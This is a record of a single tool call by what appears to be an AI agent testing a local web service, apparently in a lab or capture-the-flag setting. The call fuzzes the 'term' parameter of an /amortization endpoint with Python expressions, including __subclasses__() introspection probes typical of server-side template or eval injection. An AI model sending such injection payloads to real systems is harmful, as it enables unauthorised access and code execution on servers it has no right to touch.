# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y"},"max-body-size":100,"max-requests":7,"packet":"GET /amortization?term={{params(expr)}} HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n","timeout":10,"variables":{"expr":["[1%2C2%2C3].count(1)","().__class__.__base__.__subclasses__()[0].__name__==%27type%27","(7*7==49)*1","[].__len__()","().__class__.__base__.__subclasses__().count(().__class__)","%27abc%27.count(%27a%27)","().__class__.__name__==%27tuple%27"]}},"identifier":"minimal_stmt_probe"}
```

